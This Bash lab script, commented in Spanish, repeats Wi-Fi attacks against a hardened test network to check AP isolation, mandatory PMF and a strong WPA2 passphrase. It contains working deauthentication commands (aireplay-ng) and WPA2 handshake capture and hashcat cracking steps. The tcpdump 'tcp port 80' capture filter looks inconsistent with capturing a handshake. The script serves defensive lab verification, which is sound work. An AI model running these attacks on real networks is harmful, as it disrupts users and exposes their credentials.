#!/usr/bin/env bash
# =============================================================================
# 08 - Repetir los ataques contra la red endurecida
# MAQUINA : parrot
# ORDEN   : ultimo del Ej.1. Requiere 07-hardening-ap.sh.
# RESULT  : tres pruebas que muestran el efecto de cada contramedida
# =============================================================================
set -uo pipefail
export PATH="$PATH:/usr/sbin:/sbin"
AP=02:00:00:00:00:00
STA0=$(cat /sys/class/net/sta0/address)

echo "=== 1. ap_isolate: dos clientes del mismo AP no deben verse ==="
# ping -I fuerza la interfaz de salida; sin aislamiento el AP reenvia el unicast
ping -c3 -W1 -I sta0 192.168.70.3 | tail -2
echo "esperado: 100% packet loss"

echo
echo "=== 2. PMF obligatorio: el deauth no debe desconectar al cliente ==="
sudo iw dev mon0 set channel 1
sudo timeout 20 aireplay-ng --deauth 4 -a "$AP" -c "$STA0" mon0 >/dev/null 2>&1
sleep 3
iw dev sta0 link | head -2
echo "esperado: sigue 'Connected to ...' (en WPA2 el mismo deauth lo botaba)"

echo
echo "=== 3. Passphrase fuerte: el diccionario se agota ==="
# Se levanta un AP WPA2 con la clave fuerte de 13 caracteres y se ataca igual
sudo pkill hostapd 2>/dev/null; sudo pkill -x wpa_supplicant 2>/dev/null; sleep 2
sudo ip link set ap0 down; sudo ip link set sta0 down; sleep 1
sudo hostapd -B -f /tmp/hp-strong.log /home/user/lab/hostapd-wpa2-strong.conf
sleep 2
sudo ip link set sta0 up
sudo wpa_supplicant -i sta0 -c /home/user/lab/sta-strong.conf -B
sleep 6

rm -f /home/user/lab/strong-*.cap
sudo timeout 30 tcpdump -i mon0 -s0 -w /home/user/lab/strong.pcap "tcp port 80" >/dev/null 2>&1 &
sleep 2
sudo pkill -x wpa_supplicant; sleep 1
sudo wpa_supplicant -i sta0 -c /home/user/lab/sta-strong.conf -B
sleep 12
sudo pkill -x tcpdump 2>/dev/null || true

hcxpcapngtool -o /home/user/lab/strong.22000 /home/user/lab/strong.pcap 2>&1 | grep -i written
hashcat -m 22000 /home/user/lab/strong.22000 /home/user/lab/wl.txt -D 1 --potfile-disable | grep -E "Status|Recovered"
echo "esperado: Status: Exhausted, 0/1 recuperadas"
